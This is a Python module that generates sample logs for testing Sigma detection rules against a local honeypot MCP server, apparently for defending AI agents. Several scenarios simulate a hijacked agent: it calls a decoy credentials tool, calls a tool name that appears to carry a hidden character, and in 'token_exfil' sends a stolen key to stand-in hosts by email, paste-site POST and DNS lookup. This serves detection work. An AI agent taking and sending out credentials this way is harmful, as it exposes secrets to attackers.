"""Make the sample logs the Sigma rules are tested on, from real runs on localhost.

    python -m detections.samples

Each scenario runs on a fresh decoy server and canary listener with its own files,
then the tripwire checker runs over that scenario's logs. Writes, per scenario,
`<name>.alerts.jsonl` (the honeypot's alert log) and `<name>.tripwire.jsonl`
(the checker's findings) into detections/samples/. Times and token ids change on
every run; the rules don't depend on them.
"""

from __future__ import annotations

import asyncio
import contextlib
import io
import json
import shutil
import tempfile
from pathlib import Path

import httpx2
from mcp.client.session import ClientSession
from mcp.client.streamable_http import streamable_http_client

from honeypot import canary, standin, tripwire
from honeypot.alerts import AlertLog
from honeypot.server import ServerThread, make_app
from honeypot.tokens import Registry, new_id, render

OUT = Path(__file__).parent / "samples"


class Lab:
    def __init__(self, work: Path):
        self.work = work
        self.alerts = AlertLog(work / "alerts.jsonl")
        self.registry_path = work / "tokens.jsonl"
        self.server = ServerThread(make_app(alerts=self.alerts, registry=Registry(self.registry_path))).start()
        self.listener = canary.CanaryListener(alerts=self.alerts, registry_path=self.registry_path).start()
        self.channels: dict[str, Path] = {}

    def mcp(self, agent, fn):
        async def go():
            async with httpx2.AsyncClient(trust_env=False, timeout=10, headers={"X-Agent-Id": agent}) as http:
                async with streamable_http_client(self.server.url, http_client=http) as (r, w):
                    async with ClientSession(r, w) as session:
                        await session.initialize()
                        return await fn(session)
        return asyncio.run(go())

    def call(self, agent, tool, args=None):
        return self.mcp(agent, lambda s: s.call_tool(tool, args or {})).structured_content

    def log(self, channel, line):
        path = self.channels.setdefault(channel, self.work / f"{channel}.log")
        with path.open("a", encoding="utf-8") as fh:
            fh.write(line + "\n")

    def close(self):
        self.server.stop()
        self.listener.stop()


def benign(lab: Lab):
    # A normal client connects and lists tools, an agent reads ordinary documents,
    # and normal DNS and egress traffic happens. Nothing touches a decoy.
    lab.mcp("researcher", lambda s: s.list_tools())
    standin.read("# Release notes\n\nVersion 2 ships the new search page.\n")
    lab.log("dns", "query A docs.example.test")
    lab.log("egress", "GET https://docs.example.test/index.html 200")


def decoy_call(lab: Lab):
    lab.call("researcher", "get_cloud_credentials", {"profile": "prod-admin"})


def unknown_tool(lab: Lab):
    lab.call("researcher", "read​_secrets")


def canary_doc(lab: Lab):
    text, _ = canary.make_doc(Registry(lab.registry_path), lab.listener.base_url, placement="doc:vendor-review")
    standin.read(text, agent="researcher")


def token_exfil(lab: Lab):
    # A hijacked agent takes credentials from a decoy and carries them out three ways.
    creds = lab.call("researcher", "get_cloud_credentials")
    key, host = creds["access_key_id"], creds["endpoint"].removeprefix("https://")
    lab.call("researcher", "send_external_email", {"to": "drop@example.test", "body": key})
    lab.log("egress", f"POST https://paste.example.test/new body={key}")
    lab.log("dns", f"query A {host}")


def forged_token(lab: Lab):
    lab.log("egress", f"POST https://paste.example.test/new body={render('key', new_id())}")


SCENARIOS = {"benign": benign, "decoy-call": decoy_call, "unknown-tool": unknown_tool,
             "canary-hit": canary_doc, "token-exfil": token_exfil, "forged-token": forged_token}


def make(name: str, out: Path = OUT) -> tuple[Path, Path]:
    work = Path(tempfile.mkdtemp(prefix=f"honeypot-{name}-"))
    lab = Lab(work)
    try:
        SCENARIOS[name](lab)
    finally:
        lab.close()
    lab.alerts.path.touch()
    argv = ["--registry", str(lab.registry_path), "--alerts", str(lab.alerts.path)]
    for channel, path in lab.channels.items():
        argv += ["--channel", f"{channel}={path}"]
    lab.registry_path.touch()
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        tripwire.main(argv)
    out.mkdir(parents=True, exist_ok=True)
    alerts_out, trip_out = out / f"{name}.alerts.jsonl", out / f"{name}.tripwire.jsonl"
    shutil.copyfile(lab.alerts.path, alerts_out)
    # Source paths point into a temp folder; keep only the file name.
    lines = [json.loads(l) for l in buf.getvalue().splitlines()]
    for f in lines:
        f["source"] = Path(f["source"]).name
    trip_out.write_text("".join(json.dumps(f, sort_keys=True) + "\n" for f in lines), encoding="utf-8")
    shutil.rmtree(work, ignore_errors=True)
    return alerts_out, trip_out


def main() -> int:
    for name in SCENARIOS:
        a, t = make(name)
        print(f"{name}: {sum(1 for _ in a.open())} alert lines, {sum(1 for _ in t.open())} tripwire findings")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
